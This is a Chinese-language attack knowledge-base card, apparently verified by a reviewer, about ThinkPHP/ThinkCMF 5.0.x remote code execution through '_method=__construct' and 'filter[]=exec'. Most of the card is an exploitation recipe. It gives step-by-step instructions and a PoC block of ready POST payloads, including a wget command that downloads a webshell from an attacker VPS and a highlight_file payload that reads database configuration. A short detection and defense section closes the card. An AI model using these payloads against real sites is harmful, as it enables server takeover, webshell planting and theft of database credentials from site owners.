---
id: web-php-framework-thinkphp-method-filter-exec-wget-webshell
title: ThinkPHP _method=__construct&filter[]=exec 命令通道：exec 无回显时用 wget 拉 webshell 落盘
type: scenario
domain: web
path: web/php/framework
technique: thinkphp-method-filter-exec-command-channel
tags:
- php
- thinkphp
- thinkcmf
- rce
- filter
- exec
- wget
- webshell
- disable-functions
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V947
  verified_at: '2026-11-18T03:43:36+08:00'
  notes: 已对照原文与图02-08核对：图02 报错页 ThinkPHP V5.0.24；图03 phpinfo disable_functions 列表含 passthru/system/pcntl_exec 等但无 exec（确认卡片核心前提）；图04 highlight_file /etc/passwd 无返回；图05 index.php 显示 define('THINKCMF_VERSION','5.0.24')（ThinkCMF 二次开发站）；图06 database.php 读出 MySQL 配置；图07 s=whoami + _method=__construct&method=&filter[]=exec 无回显；wget vps/a.txt 成功落盘、后续拉 shell.php 并蚁剑连接成功（图08）。原文末条 s=exec vps:1377/shell.php 语义可疑，卡内已注明疑为 wget 笔误并按已验证 wget 通道描述。dedup_review 成立：既有 web-php-framework-thinkphp-5x-call-user-func-filter-post-rce 为 call_user_func 零参函数/assert 代码执行、未涉及 filter[]=exec 与 exec 无回显+wget 副作用落马；与 invokefunction-captcha（filter[]=system&server[REQUEST_METHOD]）触发面与场景亦不同。版本 5.0.24 为目标环境版本（页面显示本应修复但二次开发站可打），按规则不填 affected_versions。未验证点：PoC 未本机复跑；原文端口 1337/1377 前后不一致，卡内统一 1337。
url: /docs/web/php/framework/web-php-framework-thinkphp-method-filter-exec-wget-webshell/
draft: false
kb_aliases:
- TP filter exec 无回显
- ThinkPHP filter[]=exec
- _method=__construct filter exec
- TP5 wget 写 webshell
- filter[]=highlight_file 读源码
- ThinkCMF 5.0.24 RCE
---

## 一句话结论

ThinkPHP 5.0.x 的 `_method=__construct` 属性覆盖链不仅能调 `call_user_func`/`assert`，还可以把 `filter[]` 直接设为 `exec`，让框架对请求参数值执行 `exec(value)`；`exec` 不回显输出，看似"没反应"，但命令副作用真实发生——用 `wget <vps>/shell.php` 即可把 webshell 拉进当前 Web 目录，再用 `filter[]=highlight_file` 读源码拿到配置与版本确认。

## 原理

- **属性覆盖 + 过滤器回调**：`Request::method()` 发现 `$_POST['_method']` 后执行 `$this->{$this->method}($_POST)`，`_method=__construct` 即用整份 POST 数组重新构造 Request，覆盖 `method`、`filter`、`get` 等属性。之后框架读取请求参数时对值执行 `call_user_func($filter, $value)`。
- **为什么是 exec**：目标 `disable_functions` 禁用了 `passthru/system/assert` 等一批函数，但 `exec` 不在列表；把 `filter[]=exec` 设上，请求参数 `s` 的值就作为 `exec` 的命令参数执行。`method=` 留空配合属性覆盖保证过滤器作用于预期数据源。
- **为什么没回显**：PHP 的 `exec()` 只返回命令输出的最后一行且不直接输出，框架也不会打印其返回值；`system/passthru` 才会回显。因此 `s=whoami` 返回空白**不代表没执行**，要用有副作用的命令验证：`s=wget http://vps/a.txt` 成功后服务器出现文件。
- **拉马**：把 webshell 放在攻击者 VPS 的 HTTP 服务上，用同一条 `wget` 通道下载到站点当前工作目录（Web 根），浏览器/蚁剑访问即得 shell。
- **读源码**：同一 filter 机制把 `filter[]` 换成 `highlight_file`、数据源 `method=GET`、`get[]` 指定路径即可高亮读取任意 PHP 源码；原文用它读取 index.php 确认 `THINKCMF_VERSION '5.0.24'`、读取 database.php 获取数据库配置。
- **版本判断不可靠**：页面报错与文件里显示 `ThinkPHP V5.0.24`/`THINKCMF_VERSION 5.0.24`，按公开结论该版本应已修复 `_method` RCE，但目标为二次开发/阉割版仍可打；遇到 5.0.24 不要直接放弃。

## 触发条件

- ThinkPHP 5.0.x（或基于其二次开发的 CMS，如 ThinkCMF）保留 `_method` 动态方法调用与 `filter` 属性覆盖，且能从任意入口进入框架（本例 `index.php?s=captcha`）。
- `exec` 等至少一个命令执行函数未被 `disable_functions` 禁用（原目标禁用了 system/passthru/assert 等，未禁 exec）。
- 攻击者可访问站点，且有可用的外网 VPS 提供 HTTP 下载与回连验证。
- Web 工作目录可写（wget 落在当前目录即站点目录）。

## 利用步骤

1. 报错页确认框架版本；访问 `?s=captcha` 等入口。
2. 先用 `_method=__construct&method=get&filter[]=call_user_func&get[]=phpinfo` 确认过滤器回调可用，并从 phpinfo 读取 `disable_functions` 列表，找没被禁用的执行函数。
3. 发现 `exec` 可用后，POST `s=whoami&_method=__construct&method=&filter[]=exec`；无回显属正常，继续用 `s=wget http://vps/a.txt&_method=__construct&method=&filter[]=exec` 验证副作用（服务器出现 a.txt）。
4. 在 VPS 放置 JSP/PHP webshell 并起 HTTP 服务，用同样通道 `wget http://vps:port/shell.php` 下载到 Web 目录。
5. 访问/蚁剑连接 shell，确认命令执行。
6. 期间可用 `filter[]=highlight_file&method=GET&get[]=<绝对路径>` 读取源码、数据库配置等（原目标 /etc/passwd 读取因权限失败，改为读站点自身 PHP 文件成功）。

## PoC

```text
# 确认过滤器回调
POST /index.php?s=captcha
_method=__construct&method=get&filter[]=call_user_func&get[]=phpinfo

# exec 命令通道（无回显，属正常）
POST /index.php?s=captcha
s=whoami&_method=__construct&method=&filter[]=exec

# 用副作用命令验证并拉马
POST /index.php?s=captcha
s=wget http://vps:1337/a.txt&_method=__construct&method=&filter[]=exec
POST /index.php?s=captcha
s=wget http://vps:1337/shell.php&_method=__construct&method=&filter[]=exec
```

```text
# 读源码/配置
POST /index.php?s=captcha
_method=__construct&filter[]=highlight_file&method=GET&get[]=/var/www/html/index.php
```

原文最后一条 payload 写作 `s=exec vps:1377/shell.php&_method=__construct&method=&filter[]=exec`，语义可疑（疑为 `wget` 笔误）；此前 `wget vps/a.txt` 写文件成功与蚁剑连接截图证明该通道已打通。目标 phpMyAdmin/adminer 与后台弱口令均未成功，C 段扫描也未发现可利用入口，最终靠该 RCE 拿 shell。

## 变体与关联

- `filter[]=system`/`passthru` 有回显，优先尝试；被禁用时按 phpinfo 中 `disable_functions` 逐个找可用函数（exec、shell_exec、popen 等）。
- `filter[]=call_user_func`/`assert` 做零参函数调用或 PHP5 代码执行见既有卡；`_method=filter` 为 `__construct` 被 WAF 拦截时的替代链。
- 日志/session 写马链适用于完全禁用命令函数的目标；本卡适用于"只剩 exec"这类半禁用环境。
- `highlight_file`/`scandir` 等读文件函数可组合 `filter[]` 做源码审计与路径枚举。

## 检测与防御

- 升级 ThinkPHP/ThinkCMF 到修复版本或二次开发中移除 `_method` 动态调用，白名单只允许标准 HTTP 动词；禁用 `filter` 属性覆盖。
- `disable_functions` 覆盖全部命令执行函数（exec/shell_exec/popen/proc_open/passthru/system），并限制 `wget/curl` 出网。
- 检测：POST 体出现 `_method=__construct` 与 `filter[]=exec`/`highlight_file`/`call_user_func`；Web 目录出现新文件、可疑 wget/curl 进程与对外下载请求。
